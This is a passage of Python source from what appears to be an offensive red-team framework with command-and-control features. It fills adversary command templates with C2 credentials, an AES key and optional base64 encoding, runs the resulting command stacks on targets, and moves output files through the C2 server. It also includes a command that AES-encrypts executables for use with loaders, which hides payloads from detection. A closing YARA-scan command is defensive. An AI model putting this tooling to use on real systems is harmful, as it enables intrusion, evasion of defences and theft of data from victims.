            "self.params['user_agent_2']": f"{self.params['user_agent_2']}",
            "self.params['user_agent_3']": f"{self.params['user_agent_3']}",
            "self.params['url_traffic_1']": f"{self.params['url_traffic_1']}",
            "self.params['url_traffic_2']": f"{self.params['url_traffic_2']}",
            "self.params['url_traffic_3']": f"{self.params['url_traffic_3']}",
            "{stealth}": "True",
        }
        replacements.update(
            {
                "lport": self.params["lport"],
                "username": c2_user,
                "password": c2_pass,
                "platform": adversary["target_os"],
                "sleep": str(adversary["sleep"]),
                "malleable": self.params["c2_malleable_route"],
                "useragent": self.params["user_agent_lin"]
                if adversary["target_os"] == "linux"
                else self.params["user_agent_win"],
                "key": AES_KEY_hex,
            }
        )
        command = replace_placeholders(adversary["command"], replacements)
        if adversary.get("encoder") == "base64":
            replacements["base64_command"] = base64.b64encode(command.encode()).decode()
        if adversary.get("replace_command"):
            replace_command = replace_placeholders(adversary.get("replace_command"), replacements)
            self.cmd(replace_command)
        if adversary.get("compile"):
            compile = replace_placeholders(adversary.get("compile"), replacements)
            self.cmd(compile)

        self._patch_template_if_needed(adversary, path, replacements)

        commands = self._build_command_stack(adversary, replacements)
        self._display_adversary_info(adversary, commands)

        if not confirm:
            confirm = input("Execute stack? (l)ocal, (r)emote, (n)o: ").strip().lower() or "n"

        self._execute_commands(confirm, commands["remote"])

        output_filename = f"output_{adversary['name']}.txt"
        remote_output_path = os.path.join(adversary["target_path"], output_filename)
        local_output_path = os.path.join(path, "sessions", "uploads", output_filename)

        if confirm == "l":
            subprocess.run(shlex.split(f"cp {remote_output_path} {local_output_path}"))
            for file in glob.glob(f"{path}/sessions/uploads/*"):
                self.upload_file_to_c2(file, self.c2_clientid)
        elif confirm == "r":
            self.issue_command_to_c2(f"upload:{output_filename}", self.c2_clientid)
            self.download_file_from_c2(output_filename, self.c2_clientid)

    @cmd2.with_category("04. Post-Exploitation")
    def do_add2find(self, line=""):
        """
        Add a new custom command to the 'find' system, saved in user_commands.json.

        Usage: add2find
        You will be prompted for:
        - Alias (descriptive name)
        - Command (the actual shell/command to execute)

        Example:
        Alias: LIN My Custom Recon
        Command: find / -name "*.log" 2>/dev/null

        The command will be available in 'find' immediately and persist across sessions.
        """
        alias = input("Enter alias (e.g., 'LIN My Custom Script'): ").strip()
        if not alias:
            print_error("Alias cannot be empty.")
            return

        command = input("Enter command: ").strip()
        if not command:
            print_error("Command cannot be empty.")
            return

        self.save_user_command(alias, command)

    @cmd2.with_category("04. Post-Exploitation")
    def do_rmfromfind(self, line):
        """
        Remove a custom command by index (as shown in 'find').

        Only removes user-added commands (not defaults).
        """
        user_commands = self.load_user_commands()
        if not user_commands:
            print_msg("No custom commands to remove.")
            return

        print_msg("Custom commands (user-added):")
        for i, (alias, cmd) in enumerate(user_commands):
            print(f"  {i + 1}. {alias} → {cmd}")

        try:
            idx = int(input("Enter number to delete: ")) - 1
            if 0 <= idx < len(user_commands):
                removed = user_commands.pop(idx)
                filepath = "user_commands.json"
                with open(filepath, "w") as f:
                    json.dump(user_commands, f, indent=4)
                print_msg(f"Removed: {removed[0]}")
            else:
                print_error("Invalid index.")
        except ValueError:
            print_error("Please enter a number.")

    @cmd2.with_category("04. Post-Exploitation")
    def do_aes_pe(self, line):
        """Encrypt with AES and random key to PE EXE file, to usage with loaders.

        Usage: aes_pe
        You will be prompted for:
        - the PE Exe file (descriptive name)

        Example:
        aes_pe

        The files key.bin and cipher.bin will be available in 'sessions' immediately and persist across the web server.
        """
        try:
            exe = get_users_dic("exe")
        except Exception as exc:
            self.display_toastr(f"Failed getting file: {exc}", type="error")
            return
        if not exe:
            print_error("No .exe files found in 'sessions/' directory.")
            return

        file = open(exe, "rb")
        content = file.read()
        KEY = urandom(16)
        ciphertext, key = AESencrypt(content, KEY)
        dropFile(KEY, ciphertext)
        self.display_toastr(
            f"The files cipher.bin and key.bin are witchcrafted in sessions directory for the file: {exe}", type="info"
        )
        return

    @cmd2.with_category("04. Post-Exploitation")
    def do_yara_scan(self, line):
        """Scan files or directories with YARA rules for malware/IOCs.

        Usage: yara_scan <target_path> [--download-rules]

        Scans the target path with default LazyOwn YARA rules covering
        webshells, Cobalt Strike, reverse shells, credential theft, and
        persistence mechanisms.  Auto-installs yara-python if missing.
        """
        args = line.strip().split()
        if not args:
            print_error("Usage: yara_scan <target_path> [--download-rules]")
            return

        target = args[0]
        download_rules = "--download-rules" in args

        if not os.path.exists(target):
            print_error(f"Target not found: {target}")
            return

        try:
            import yara  # noqa: F401
        except ImportError:
            print_msg("yara-python not found.  Installing...")
            self.cmd(f"{sys.executable} -m pip install yara-python --quiet")
            import yara  # noqa: F401, F811

        from modules.yara_scanner import YaraScanner, create_default_rules

        scanner = YaraScanner(auto_compile=False)

        if download_rules:
            print_msg("Downloading community YARA rules...")
            scanner.download_community_rules()

        print_msg("Compiling default YARA rules...")
        create_default_rules()
        scanner.compile_all()

        if scanner.rule_count == 0:
            print_error("No YARA rules loaded.")
            return

        print_msg(f"Scanning with {scanner.rule_count} rules...")

        if os.path.isfile(target):
            results = scanner.scan_file(target)
            if results:
                for match in results:
                    print_msg(f"  Rule: {match.get('rule', '?')}")
                    print_msg(f"  Tags: {match.get('tags', [])}")
                    if "meta" in match:
                        for k, v in match["meta"].items():
                            print_msg(f"  {k}: {v}")
                    print_msg("---")
            else:
                print_msg("No matches found.")
        else:
            results = scanner.scan_directory(target)
            for file_result in results:
                print_msg(f"\nFile: {file_result['file']}")
                print_msg(f"  SHA256: {file_result['sha256']}")
                for match in file_result.get("matches", []):
                    print_msg(f"  Rule: {match.get('rule', '?')}")
                    print_msg(f"  Tags: {match.get('tags', [])}")
            if not results:
                print_msg("No matches found.")

        print_msg(f"\nScanned {len(results)} matches across target.")
